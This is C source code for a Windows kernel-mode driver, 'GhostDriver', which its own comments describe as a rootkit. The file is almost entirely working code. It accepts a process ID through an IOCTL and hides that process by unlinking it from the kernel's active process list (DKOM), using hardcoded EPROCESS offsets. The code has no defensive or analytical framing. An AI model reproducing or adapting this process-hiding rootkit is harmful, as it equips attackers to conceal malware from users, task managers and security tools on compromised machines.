#include <ntddk.h>
#include <wdf.h>

// Shared IOCTL between User Mode and Kernel Mode
#define IOCTL_GHOST_HIDE_PROCESS CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Forward declarations
DRIVER_INITIALIZE DriverEntry;
DRIVER_UNLOAD GhostUnload;
NTSTATUS GhostCreateClose(PDEVICE_OBJECT DeviceObject, PIRP Irp);
NTSTATUS GhostDeviceControl(PDEVICE_OBJECT DeviceObject, PIRP Irp);

// Global variable for the Device Object
PDEVICE_OBJECT g_DeviceObject = NULL;
UNICODE_STRING g_DeviceName = RTL_CONSTANT_STRING(L"\\Device\\GhostDriver");
UNICODE_STRING g_SymLinkName = RTL_CONSTANT_STRING(L"\\DosDevices\\GhostDriver");

// Windows 10/11 x64 offsets (These change with every Windows version!)
// For a robust rootkit, these are found dynamically.
// These are EXAMPLE offsets for a specific build.
// User must update these based on their specific kernel version or use symbol resolution.
ULONG g_ActiveProcessLinksOffset = 0x448; // Example for Win10 20H2/21H1
ULONG g_UniqueProcessIdOffset = 0x440;    // Example for Win10 20H2/21H1

typedef struct _PROCESS_LIST_ENTRY {
    LIST_ENTRY ActiveProcessLinks;
} PROCESS_LIST_ENTRY, *PPROCESS_LIST_ENTRY;


NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
    UNREFERENCED_PARAMETER(RegistryPath);
    NTSTATUS status;

    DbgPrint("[-] GhostDriver: DriverEntry called.\n");

    DriverObject->DriverUnload = GhostUnload;
    DriverObject->MajorFunction[IRP_MJ_CREATE] = GhostCreateClose;
    DriverObject->MajorFunction[IRP_MJ_CLOSE] = GhostCreateClose;
    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = GhostDeviceControl;

    status = IoCreateDevice(DriverObject, 0, &g_DeviceName, FILE_DEVICE_UNKNOWN, FILE_DEVICE_SECURE_OPEN, FALSE, &g_DeviceObject);
    if (!NT_SUCCESS(status)) {
        DbgPrint("[-] GhostDriver: IoCreateDevice failed: 0x%X\n", status);
        return status;
    }

    status = IoCreateSymbolicLink(&g_SymLinkName, &g_DeviceName);
    if (!NT_SUCCESS(status)) {
        DbgPrint("[-] GhostDriver: IoCreateSymbolicLink failed: 0x%X\n", status);
        IoDeleteDevice(g_DeviceObject);
        return status;
    }

    DbgPrint("[-] GhostDriver: Logic loaded successfully. Waiting for IOCTL.\n");
    return STATUS_SUCCESS;
}

VOID GhostUnload(PDRIVER_OBJECT DriverObject) {
    UNREFERENCED_PARAMETER(DriverObject);
    DbgPrint("[-] GhostDriver: Unload called.\n");
    IoDeleteSymbolicLink(&g_SymLinkName);
    IoDeleteDevice(g_DeviceObject);
}

NTSTATUS GhostCreateClose(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    UNREFERENCED_PARAMETER(DeviceObject);
    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_SUCCESS;
}

// THE CORE ROOTKIT LOGIC: DKOM (Direct Kernel Object Manipulation)
NTSTATUS HideProcess(ULONG targetPid) {
    PEPROCESS CurrentProcess = NULL;
    PEPROCESS TargetProcess = NULL;
    PLIST_ENTRY CurrentListEntry = NULL;
    PLIST_ENTRY NextListEntry = NULL;
    PLIST_ENTRY PrevListEntry = NULL;
    ULONG CurrentPid = 0;

    DbgPrint("[-] GhostDriver: Attempting to hide PID: %d\n", targetPid);

    // Get a handle to the EPROCESS of the target
    NTSTATUS status = PsLookupProcessByProcessId((HANDLE)targetPid, &TargetProcess);
    if (!NT_SUCCESS(status)) {
        DbgPrint("[-] GhostDriver: Failed to find process with PID %d\n", targetPid);
        return status;
    }

    // Unlinking Logic
    // DANGER: We are modifying kernel structures without a lock.
    // In a real stable driver, we would acquire the ActiveProcessLinks lock.
    
    // We navigate to the ActiveProcessLinks of the target process
    // Note: this uses the hardcoded offset logic.
    PLIST_ENTRY TargetListEntry = (PLIST_ENTRY)((ULONG_PTR)TargetProcess + g_ActiveProcessLinksOffset);

    // Unlink:
    // P -> T -> N
    // Becomes:
    // P -> N
    // N -> P
    PrevListEntry = TargetListEntry->Blink;
    NextListEntry = TargetListEntry->Flink;

    PrevListEntry->Flink = NextListEntry;
    NextListEntry->Blink = PrevListEntry;

    // Point the hidden process to itself so it doesn't crash if it tries to traverse
    TargetListEntry->Flink = TargetListEntry;
    TargetListEntry->Blink = TargetListEntry;

    ObDereferenceObject(TargetProcess);
    DbgPrint("[-] GhostDriver: Process %d hidden (unlinked) successfully!\n", targetPid);
    return STATUS_SUCCESS;
}

NTSTATUS GhostDeviceControl(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    UNREFERENCED_PARAMETER(DeviceObject);
    PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(Irp);
    NTSTATUS status = STATUS_SUCCESS;
    ULONG targetPid = 0;
    ULONG inputLen = stack->Parameters.DeviceIoControl.InputBufferLength;

    switch (stack->Parameters.DeviceIoControl.IoControlCode) {
    case IOCTL_GHOST_HIDE_PROCESS:
        if (inputLen < sizeof(ULONG)) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }
        
        targetPid = *(ULONG*)Irp->AssociatedIrp.SystemBuffer;
        status = HideProcess(targetPid);
        break;

    default:
        status = STATUS_INVALID_DEVICE_REQUEST;
        break;
    }

    Irp->IoStatus.Status = status;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return status;
}
